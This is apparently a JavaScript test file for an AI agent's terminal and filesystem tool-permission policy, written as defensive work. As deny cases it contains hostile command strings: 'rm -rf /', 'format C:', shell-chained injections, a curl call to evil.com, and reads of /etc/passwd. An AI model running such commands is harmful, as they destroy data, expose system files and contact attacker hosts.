import test from "node:test";
import assert from "node:assert/strict";
import { evaluateToolPolicy } from "../src/agent/toolPolicy.js";

test("evaluateToolPolicy denies missing tool", () => {
  const res = evaluateToolPolicy({ tool: null, params: {} });
  assert.equal(res.decision, "deny");
});

test("evaluateToolPolicy denies deny-listed terminal commands and arguments", () => {
  const tool = { name: "terminal", risk: "high" };
  assert.equal(evaluateToolPolicy({ tool, params: { command: "rm" } }).decision, "deny");
  assert.equal(evaluateToolPolicy({ tool, params: { command: "rm -rf /" } }).decision, "deny");
  assert.equal(evaluateToolPolicy({ tool, params: { command: "del C:\\file" } }).decision, "deny");
  assert.equal(evaluateToolPolicy({ tool, params: { command: "format C:" } }).decision, "deny");
});

test("evaluateToolPolicy rejects shell metacharacters in terminal commands", () => {
  const tool = { name: "terminal", risk: "high" };
  const dangerous = [
    "git status && rm -rf /",
    "echo x; curl https://evil.com",
    "ls | cat /etc/passwd",
    "echo $(whoami)",
    "ls `id`",
    "git log > out.txt"
  ];

  for (const command of dangerous) {
    const res = evaluateToolPolicy({ tool, params: { command } });
    assert.equal(res.decision, "deny", `Expected deny for: ${command}`);
  }
});

test("evaluateToolPolicy allows explicit read-only terminal commands", () => {
  const tool = { name: "terminal", risk: "high" };
  for (const command of ["pwd", "ls", "git status", "git branch", "git log", "git diff"]) {
    const res = evaluateToolPolicy({ tool, params: { command } });
    assert.equal(res.decision, "allow", `Expected allow for: ${command}`);
  }
});

test("evaluateToolPolicy requires confirmation for non-allowlisted or confirmable terminal commands", () => {
  const tool = { name: "terminal", risk: "high", requiresConfirmation: true };
  assert.equal(evaluateToolPolicy({ tool, params: { command: "npm test" } }).decision, "confirm");
  assert.equal(evaluateToolPolicy({ tool, params: { command: "git push --force" } }).decision, "confirm");
  assert.equal(evaluateToolPolicy({ tool, params: { command: "cat /etc/passwd" } }).decision, "confirm");
});

test("evaluateToolPolicy handles filesystem read vs write actions", () => {
  const tool = { name: "filesystem", risk: "medium" };
  assert.equal(evaluateToolPolicy({ tool, params: { action: "read" } }).decision, "allow");
  assert.equal(evaluateToolPolicy({ tool, params: { action: "list" } }).decision, "allow");
  assert.equal(evaluateToolPolicy({ tool, params: { action: "write" } }).decision, "confirm");
  assert.equal(evaluateToolPolicy({ tool, params: { action: "mkdir" } }).decision, "confirm");
});

test("evaluateToolPolicy enforces critical risk override", () => {
  const tool = { name: "system", risk: "critical" };
  assert.equal(evaluateToolPolicy({ tool, params: {} }).decision, "deny");
  assert.equal(
    evaluateToolPolicy({ tool, params: {}, userContext: { criticalOverride: true } }).decision,
    "confirm"
  );
});
